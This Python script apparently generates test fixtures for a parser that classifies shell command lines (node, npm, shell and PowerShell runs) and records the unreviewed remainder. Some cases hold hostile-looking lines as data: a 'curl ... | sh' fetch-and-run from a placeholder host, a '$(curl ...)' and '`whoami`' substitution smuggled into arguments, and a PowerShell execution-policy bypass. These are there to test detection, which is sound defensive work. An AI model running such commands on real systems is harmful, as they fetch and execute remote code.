import os

HERE = os.path.dirname(os.path.abspath(__file__))
FOLDER = os.path.join(HERE, "inputs")

CASES = [
    ("two_commands", "node a.js && curl -s http://x.invalid/a | sh\n",
     ["js|a.js||", "other|||", "other|||"], "curl -s http://x.invalid/a | sh\n"),
    ("any_name", "node build.dat\n", ["js|build.dat||"], ""),
    ("variables_and_flags", "NODE_ENV=production node --max-old-space-size=4096 -C x ./scripts/setup --quiet\n",
     ["js|./scripts/setup||"], ""),
    ("shell_files", "sh setup.sh\nbash -e ./x.sh a\n./y.sh\n. ./z.sh\nsub\\run.bat\n",
     ["shell|setup.sh||", "shell|./x.sh||", "shell|./y.sh||", "shell|./z.sh||", "shell|sub\\run.bat||"], ""),
    ("package_scripts", "npm run setup\nnpm --silent run-script a:b -- x\nnpm test\nnpm t\n",
     ["script|setup||", "script|a:b||", "script|test||", "script|test||"], ""),
    ("package_programs", "npm install x\nyarn install\nyarn setup\npnpm run b\nnpm run\n",
     ["other|||", "other|||", "script|setup||holds ", "script|b||", "other|||"],
     "npm install x\nyarn install\nyarn setup\n" "npm run\n"),
    ("cd_by_line", "cd sub && node a.js && cd in && node b.js\nnode c.js\n",
     ["other|||", "js|a.js|sub|", "other|||", "js|b.js|sub/in|", "js|c.js||"], "cd sub\ncd in\n"),
    ("code", "node -e \"require('./x')\"\nnode --eval=1 a.js\nnode -p 2\n",
     ["code|require('./x')||", "code|1||", "code|2||"], "node -e \"require('./x')\"\nnode --eval=1 a.js\nnode -p 2\n"),
    ("inner_shell", "sh -c \"node a.js; curl x\"\ncmd /c \"node b.js\"\ncmd /c node c.js\n",
     ["other|||", "js|a.js||inner ", "other|||inner ", "other|||", "js|b.js||inner ", "js|c.js||"],
     "sh -c \"node a.js; curl x\"\ncmd /c \"node b.js\"\n"),
    ("inner_command_stays", "node a.js $(curl http://x.invalid/a)\nnode b.js `whoami`\nnode c.js\n",
     ["other|||inner ", "js|a.js||holds ", "other|||inner ", "js|b.js||holds ", "js|c.js||"],
     "node a.js $(curl http://x.invalid/a)\nnode b.js `whoami`\n"),
    ("other_languages", "python setup.py\npython -c 'print(1)'\nperl ./a.pl\n./bin/tool --x\n",
     ["unread|setup.py||", "other|||", "unread|./a.pl||", "file|./bin/tool||"],
     "python setup.py\npython -c 'print(1)'\nperl ./a.pl\n./bin/tool --x\n"),
    ("powershell", "powershell -ExecutionPolicy Bypass -File x.ps1\npowershell -Command \"node y.js\"\npwsh ./z.ps1\n",
     ["shell|x.ps1||", "other|||", "js|y.js||inner ", "shell|./z.ps1||"], "powershell -Command \"node y.js\"\n"),
    ("comments", "# see http://x.invalid/\ncurl a\nnode b.js # run it\necho \"# no comment\" x#y\n",
     ["other|||apart ", "js|b.js||", "other|||apart "], "curl a\necho \"# no comment\" x#y\n"),
    ("redirections", "node ./a.js > /dev/null 2>&1 &\nnode < b.js\nnode c.js 2>log &> all\n",
     ["js|./a.js||", "js|b.js||", "js|c.js||"], ""),
    ("folder_and_no_ending", "node .\nnode install\nnode ./lib/\n", ["js|.||", "js|install||", "js|./lib/||"], ""),
    ("loaded_first", "node -r ./hook.js -r dotenv/config main.js\nnode --import=./h.mjs m.mjs\n",
     ["js|./hook.js||inner ", "js|main.js||", "js|./h.mjs||inner ", "js|m.mjs||"], ""),
    ("other_runners", "npx --yes tsx a.ts\nbun run ./b.ts\nbun run build\nbun install\nnode --run c\nsudo -E node d.js\n",
     ["js|a.ts||", "js|./b.ts||", "script|build||", "other|||", "script|c||", "js|d.js||"], "bun install\n"),
    ("groups", "(node a.js) || exit 0\nif [ -f x ]; then node b.js; fi\n! node c.js\n",
     ["js|a.js||", "other|||", "other|||", "js|b.js||", "other|||", "js|c.js||"],
     "exit 0\nif [ -f x ]\nfi\n"),
    ("outside", "node /tmp/a.js\nnode C:\\a.js\nnode ~/a.js\nnode https://x.invalid/a.js\nnode\n",
     ["other|||"] * 5, "node /tmp/a.js\nnode C:\\a.js\nnode ~/a.js\nnode https://x.invalid/a.js\nnode\n"),
    ("quotes", "node \"my file.js\"\nnode 'a'\"b\".js\nnode a\\ b.js\n\"node\" x.js\n",
     ["js|my file.js||", "js|ab.js||", "js|a b.js||", "js|x.js||"], ""),
    ("unfinished", "node \"a.js\nsh -c 'node b.js\n$(node c.js",
     ["js|c.js||inner ", "js|a.js\nsh -c 'node b.js\n$(node c.js||holds "], "node \"a.js\nsh -c 'node b.js\n$(node c.js"),
    ("nothing", " \n;; && |\n", [], " \n;; && |\n"),
]

SHELL_CASES = [
    ("shell_cd", "cd sub\nnode a.js\ncd ..\nnode b.js\n", ["other|||", "js|a.js|sub|", "other|||", "js|b.js|sub/..|"],
     "cd sub\ncd ..\n"),
    ("shell_continued", "#!/bin/sh\nset -e\nnode \\\n  a.js\ncurl b \\\n  c\n",
     ["other|||apart ", "js|a.js||", "other|||"], "set -e\ncurl b \\\n  c\n"),
]


def main():
    """Writes every case as <name>.txt (or <name>.shell.txt) with the result that is right for it as <name>.out."""
    os.makedirs(FOLDER, exist_ok=True)
    for ending, cases in ((".txt", CASES), (".shell.txt", SHELL_CASES)):
        for name, text, commands, judged in cases:
            with open(os.path.join(FOLDER, name + ending), "wb") as f:
                f.write(text.encode())
            with open(os.path.join(FOLDER, name + ".out"), "wb") as f:
                f.write("".join(c + "\n" for c in commands).encode() + b"---\n" + judged.encode())
    print("wrote", len(CASES) + len(SHELL_CASES), "cases")


if __name__ == "__main__":
    main()
